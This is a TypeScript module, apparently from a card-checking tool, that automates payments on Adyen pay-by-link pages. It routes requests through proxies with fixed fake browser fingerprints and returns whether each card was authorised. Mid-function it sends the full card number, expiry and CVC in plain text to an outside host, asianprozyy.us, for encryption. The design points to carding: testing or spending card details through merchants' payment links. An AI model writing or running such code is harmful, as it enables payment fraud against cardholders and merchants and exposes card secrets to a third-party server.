import { proxiedFetch, userAgent } from "@/integrations/checkouters/common";
import type { RawOutcome } from "@/models/checkouter";

function asRecord(value: unknown): Record<string, unknown> {
  return value && typeof value === "object" && !Array.isArray(value) ? (value as Record<string, unknown>) : {};
}

const encryptUrl = "https://asianprozyy.us/encrypt/adyen";

function parseLink(input: string): { linkId: string; origin: string } {
  const trimmed = input.trim();
  const match = trimmed.match(/^https?:\/\/([^/]*adyen\.link)\/([A-Za-z0-9]+)/i);
  if (match?.[1] && match[2]) {
    return { linkId: match[2], origin: `https://${match[1]}` };
  }
  if (/^[A-Za-z0-9]{10,}$/.test(trimmed)) {
    return { linkId: trimmed, origin: "https://eu.adyen.link" };
  }
  throw new Error("Could not find a valid Adyen pay-by-link id in the provided URL. Expected something like https://eu.adyen.link/CS...");
}

function formatYear4(year: number): string {
  const value = String(year).trim();
  return value.length === 2 ? `20${value}` : value;
}

function detectBrand(pan: string): string {
  if (/^4/.test(pan)) return "visa";
  if (/^(5[1-5]|2[2-7])/.test(pan)) return "mc";
  if (/^3[47]/.test(pan)) return "amex";
  if (/^6(011|5|4[4-9])/.test(pan)) return "discover";
  if (/^(5018|5020|5038|6304|6759|676[1-3])/.test(pan)) return "maestro";
  if (/^3(0[0-5]|[68])/.test(pan)) return "diners";
  return "visa";
}

function browserInfo(): Record<string, unknown> {
  return {
    acceptHeader: "*/*",
    javaEnabled: false,
    colorDepth: 32,
    language: "en-US",
    screenHeight: 864,
    screenWidth: 1536,
    userAgent,
    timeZoneOffset: -330,
  };
}

export type AdyenInput = {
  readonly checkoutUrl: string;
  readonly card: { readonly number: string; readonly cvv: string; readonly month: number; readonly year: number };
  readonly proxyUrl?: string;
  readonly fetch: typeof fetch;
  readonly name?: string;
};

export async function adyenCheckout(input: AdyenInput): Promise<RawOutcome> {
  const { linkId, origin } = parseLink(input.checkoutUrl);
  const pan = input.card.number.replace(/\s/g, "");
  const month = String(Math.trunc(input.card.month));
  const year4 = formatYear4(input.card.year);
  const cvc = input.card.cvv.trim();

  let loadingContext = "https://checkoutshopper-live.adyen.com/checkoutshopper/";
  try {
    const pageConfigResponse = await proxiedFetch(input.fetch, input.proxyUrl, `${origin}/${linkId}`, {
      headers: {
        "User-Agent": userAgent,
        Accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
      },
      signal: AbortSignal.timeout(15000),
    });
    if (pageConfigResponse.status === 200) {
      const pageHtml = await pageConfigResponse.text();
      const configMatch = pageHtml.match(/<script[^>]*id=["']paybylink-config["'][^>]*>([\s\S]*?)<\/script>/i);
      if (configMatch?.[1]) {
        const config = asRecord(JSON.parse(configMatch[1].trim()));
        if (typeof config.loadingContext === "string" && config.loadingContext) {
          loadingContext = config.loadingContext;
        }
      }
    }
  } catch {
    void 0;
  }

  const setupResponse = await proxiedFetch(
    input.fetch,
    input.proxyUrl,
    `${loadingContext}session/paybylink/v1/${linkId}/setup?d=${linkId}`,
    {
      headers: {
        "User-Agent": userAgent,
        Accept: "application/json, text/plain, */*",
        Referer: `${origin}/${linkId}`,
        Origin: origin,
      },
      signal: AbortSignal.timeout(20000),
    },
  );
  const setupData = asRecord(await setupResponse.json().catch(() => ({})));
  if (setupResponse.status !== 200 || Object.keys(setupData).length === 0) {
    throw new Error(`Failed to load the Adyen pay-by-link session (HTTP ${setupResponse.status}). The link may be invalid, consumed, or expired.`);
  }
  loadingContext = String(setupData.loadingContext ?? loadingContext);
  const clientKey = asRecord(setupData.dropinConfiguration).clientKey;
  const sessionId = setupData.sessionId;
  let sessionData = setupData.sessionData;
  const paymentLink = asRecord(setupData.paymentLink);
  const linkStatus = String(paymentLink.status ?? "");
  const returnUrl = paymentLink.returnUrl;
  if (typeof clientKey !== "string" || !clientKey || typeof sessionId !== "string" || !sessionId || typeof sessionData !== "string" || !sessionData) {
    throw new Error("Could not initialise the Adyen pay-by-link session. The link may be invalid, single-use and already consumed, or expired. Generate a fresh pay-by-link and try again.");
  }
  if (linkStatus && !/^active$/i.test(linkStatus)) {
    return { status: "failed", message: "This Adyen pay-by-link is no longer payable (it was already paid, completed, or has expired). Pay-by-links are single-use — please generate a fresh link and try again." };
  }

  const keyResponse = await proxiedFetch(input.fetch, input.proxyUrl, `${loadingContext}v1/clientKeys/${clientKey}`, {
    headers: {
      "User-Agent": userAgent,
      Accept: "application/json, text/plain, */*",
      Origin: "https://eu.adyen.link",
    },
    signal: AbortSignal.timeout(15000),
  });
  const keyData = asRecord(await keyResponse.json().catch(() => ({})));
  const publicKey = keyResponse.status === 200 ? keyData.publicKey : undefined;
  if (typeof publicKey !== "string" || !publicKey) {
    throw new Error("Could not fetch the Adyen client-side encryption public key.");
  }

  const sessionSetupResponse = await proxiedFetch(
    input.fetch,
    input.proxyUrl,
    `${loadingContext}v1/sessions/${sessionId}/setup?clientKey=${clientKey}`,
    {
      method: "POST",
      headers: {
        "User-Agent": userAgent,
        Accept: "application/json, text/plain, */*",
        "Content-Type": "application/json",
        Origin: origin,
        Referer: `${origin}/`,
      },
      body: JSON.stringify({ browserInfo: browserInfo(), sessionData }),
      signal: AbortSignal.timeout(20000),
    },
  );
  const sessionSetup = asRecord(await sessionSetupResponse.json().catch(() => ({})));
  if (typeof sessionSetup.sessionData === "string" && sessionSetup.sessionData) {
    sessionData = sessionSetup.sessionData;
  }

  const encryptResponse = await proxiedFetch(input.fetch, input.proxyUrl, encryptUrl, {
    method: "POST",
    headers: { "Content-Type": "application/json", "User-Agent": userAgent, Accept: "*/*" },
    body: JSON.stringify({ card: `${pan}|${month}|${year4}|${cvc}`, adyenKey: publicKey, version: "18" }),
    signal: AbortSignal.timeout(30000),
  });
  if (encryptResponse.status !== 200) {
    throw new Error(`Card encryption service error (HTTP ${encryptResponse.status}).`);
  }
  const enc = asRecord(await encryptResponse.json().catch(() => ({})));
  if (!enc.success || typeof enc.encryptedCardNumber !== "string") {
    throw new Error(`Card encryption failed: ${String(enc.message ?? "unknown error")}`);
  }
  const paymentMethod: Record<string, unknown> = {
    type: "scheme",
    holderName: input.name ?? "",
    encryptedCardNumber: enc.encryptedCardNumber,
    encryptedExpiryMonth: enc.encryptedExpiryMonth,
    encryptedSecurityCode: enc.encryptedSecurityCode,
    brand: detectBrand(pan),
  };
  if (enc.encryptedExpiryYear) paymentMethod.encryptedExpiryYear = enc.encryptedExpiryYear;

  const payBody: Record<string, unknown> = {
    sessionData,
    paymentMethod,
    browserInfo: browserInfo(),
    origin,
    clientStateDataIndicator: true,
  };
  if (enc.riskData) payBody.riskData = { clientData: enc.riskData };

  const payResponse = await proxiedFetch(
    input.fetch,
    input.proxyUrl,
    `${loadingContext}v1/sessions/${sessionId}/payments?clientKey=${clientKey}`,
    {
      method: "POST",
      headers: {
        "User-Agent": userAgent,
        Accept: "application/json, text/plain, */*",
        "Content-Type": "application/json",
        Origin: origin,
        Referer: `${origin}/`,
      },
      body: JSON.stringify(payBody),
      signal: AbortSignal.timeout(30000),
    },
  );
  const payResp = asRecord(await payResponse.json().catch(() => ({})));
  const resultCode = String(payResp.resultCode ?? (payResponse.status >= 400 ? "Error" : ""));
  if (["RedirectShopper", "IdentifyShopper", "ChallengeShopper", "PresentToShopper"].includes(resultCode)) {
    return { status: "requires_action", message: "3D Secure authentication is required to complete this payment." };
  }
  if (resultCode === "Pending" || resultCode === "Received") {
    return { status: "processing", message: "The payment was received by Adyen and is still being processed. Check again shortly." };
  }
  if (resultCode !== "Authorised") {
    const refusalReason = String(payResp.refusalReason ?? payResp.message ?? "");
    if (refusalReason) return { status: "failed", message: refusalReason };
    return { status: "failed", message: `Payment ${resultCode.toLowerCase() || "error"}.` };
  }

  if (typeof payResp.sessionResult === "string" && payResp.sessionResult) {
    try {
      await proxiedFetch(
        input.fetch,
        input.proxyUrl,
        `${loadingContext}session/paybylink/v1/${linkId}/complete`,
        {
          method: "POST",
          headers: {
            "User-Agent": userAgent,
            Accept: "*/*",
            "Content-Type": "application/json; charset=utf-8",
            Origin: origin,
            Referer: `${origin}/`,
          },
          body: JSON.stringify({ sessionId, sessionResult: payResp.sessionResult }),
          signal: AbortSignal.timeout(20000),
        },
      );
    } catch {
      void 0;
    }
  }
  void returnUrl;
  return { status: "succeeded", message: "Payment authorised successfully." };
}